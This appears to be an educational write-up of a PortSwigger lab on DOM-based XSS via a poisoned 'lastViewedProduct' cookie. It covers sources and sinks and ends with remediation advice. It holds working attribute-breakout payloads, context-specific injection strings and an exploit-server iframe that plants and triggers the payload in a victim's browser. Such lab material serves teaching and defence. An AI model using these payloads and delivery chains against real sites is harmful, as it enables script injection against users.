# Web Security: DOM-Based Vulnerabilities & Cookie Manipulation

- **Category:** Web Application Security & Client-Side Exploitation
- **Skill Level:** Intermediate
- **Primary Concepts:** DOM-Based Cross-Site Scripting (DOM XSS), Source-to-Sink Data Flow, Client-Side Cookie Parsing, Execution Context Poisoning, Exploit Server Delivery
- **Case Study:** PortSwigger Web Security Academy — DOM-Based Cookie Manipulation (`lastViewedProduct`)

---

## 1. Theoretical Foundations

### 1.1 Source-to-Sink Architecture in DOM Vulnerabilities
Unlike traditional Reflected or Stored XSS where the payload is reflected in the server's HTTP response HTML, **DOM-based vulnerabilities** occur entirely within the client-side browser runtime:
- **Source:** A JavaScript property or function that accepts user-controllable input (e.g., `location.search`, `location.hash`, `document.referrer`, `document.cookie`, `window.name`).
- **Sink:** A security-sensitive DOM function or execution context that can execute arbitrary script or alter browser behavior if untrusted data is passed to it unvalidated.

```
[ Attacker Controlled Source ] (e.g. document.cookie, location.search)
             │
             ▼
[ Client-Side JavaScript Processing ] (String concatenation, regex split)
             │
             ▼
[ Dangerous DOM Execution Sink ] (e.g. document.write, element.innerHTML, eval)
             │
             ▼
   [ Arbitrary Script Execution (XSS) ]
```

### 1.2 Dangerous DOM Sinks Reference

| Execution Sink | Danger Level | Mechanism |
| :--- | :---: | :--- |
| `document.write(...)` / `document.writeln(...)` | Critical | Directly injects raw markup into the active document stream. |
| `element.innerHTML = ...` | Critical | Parses string as HTML, executing inline event handlers (`onload`, `onerror`). |
| `eval(...)` / `setTimeout(..., delay)` | Critical | Interprets string argument directly as executable JavaScript code. |
| `location.href = ...` | High | Triggers `javascript:` pseudo-protocol URL redirection. |
| `element.setAttribute('href', ...)` | High | Allows `javascript:alert(1)` in anchor links. |

---

## 2. Case Study: DOM-Based Cookie Manipulation

### Vulnerability Context
The target application maintained a feature that tracked recently viewed items:
1. When a user visited a product page (`/product?productId=1`), client-side JavaScript parsed the URL parameter and stored it in a client-readable cookie named `lastViewedProduct`.
2. On subsequent page loads, client-side script read `document.cookie`, extracted the value of `lastViewedProduct`, and reflected it directly into an `<a>` tag using `document.write()`:
   ```javascript
   function displayLastProduct() {
       var cookies = document.cookie.split(';');
       for (var i = 0; i < cookies.length; i++) {
           var nameValue = cookies[i].split('=');
           if (nameValue[0].trim() === 'lastViewedProduct') {
               var val = nameValue[1];
               document.write('<a href="' + val + '">Last Viewed Product</a>');
           }
       }
   }
   ```

### The Exploitation Chain
Because the cookie value is written directly into an HTML attribute without attribute encoding or URL schema validation:
1. **Source:** The `productId` URL query parameter.
2. **Intermediate Sink:** Cookie assignment via `document.cookie = ...`.
3. **Execution Sink:** `document.write('<a href="' + val + '">...</a>')`.

### Exploit Payload Crafting
To break out of the `href` attribute and execute arbitrary JavaScript, the following payload is injected:
```html
"><script>print()</script>
```
Or using an event handler:
```html
' onclick='alert(document.domain)'
```

### Exploit Delivery via Exploit Server
To exploit a victim asynchronously without requiring manual cookie editing:
1. The attacker hosts an exploit script on their external server that forces the victim's browser to visit the target product page with the malicious parameter:
   ```html
   <iframe src="https://vulnerable-site.net/product?productId=%22%3E%3Cscript%3Eprint()%3C/script%3E" 
           onload="if(!window.loaded){window.loaded=true; this.src='https://vulnerable-site.net/';}">
   </iframe>
   ```
2. **First Load:** The iframe loads the product page, triggering client-side script that saves the XSS payload into the victim's `lastViewedProduct` cookie.
3. **Second Load (`onload` event):** The iframe navigates the victim to the home page. The home page reads the poisoned cookie and executes the payload via `document.write()`.

---

## 3. Systematic Methodology for Auditing DOM XSS

```
[ Target Web Application ]
            │
            ▼
[ Step 1: DOM Invader & DevTools Inspection ]
  • Open Chrome DevTools -> Console / Sources.
  • Search for sources: `document.cookie`, `location.search`, `location.hash`.
  • Search for sinks: `document.write`, `innerHTML`, `outerHTML`, `eval`.
            │
            ▼
[ Step 2: Source-to-Sink Flow Tracing ]
  • Set DOM breakpoints on modified nodes.
  • Trace variables from extraction through regex, splits, and string concats.
            │
            ▼
[ Step 3: Context-Specific Breakout Testing ]
  • In HTML text context: `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>`.
  • In HTML attribute context: `">` or `' onfocus='alert(1)`.
  • In JavaScript string context: `'; alert(1); //`.
            │
            ▼
[ Step 4: Verification & Exploit PoC Delivery ]
  • Verify whether exploitation requires single-request reflection or two-stage storage.
  • Deliver PoC via exploit server iframe or redirection link.
```

---

## 4. Defensive & Real-World Remediation

### 4.1 Safe DOM Manipulation APIs
Never use `document.write()` or `innerHTML` for dynamic content rendering. Instead, use safe, context-aware DOM methods that treat input strictly as string data:
```javascript
// SECURE: Browser creates text node without parsing HTML tags
var link = document.createElement('a');
link.textContent = 'Last Viewed Product: ' + safeProductName;
link.setAttribute('href', '/product/' + encodeURIComponent(productId));
document.getElementById('recent').appendChild(link);
```

### 4.2 Cookie Security Flags
- **`HttpOnly` Flag:** Prevents client-side scripts from reading or writing sensitive cookies via `document.cookie`. If session tokens or critical state cookies are marked `HttpOnly`, they cannot be accessed or manipulated by DOM scripts.
- **`SameSite=Strict` or `Lax`:** Restricts cookies from being transmitted across cross-site iframe requests, mitigating automated exploit staging.
- **Content Security Policy (CSP):** Enforce strict CSP rules (`script-src 'self' 'nonce-...'`) to block execution of dynamically injected inline scripts.
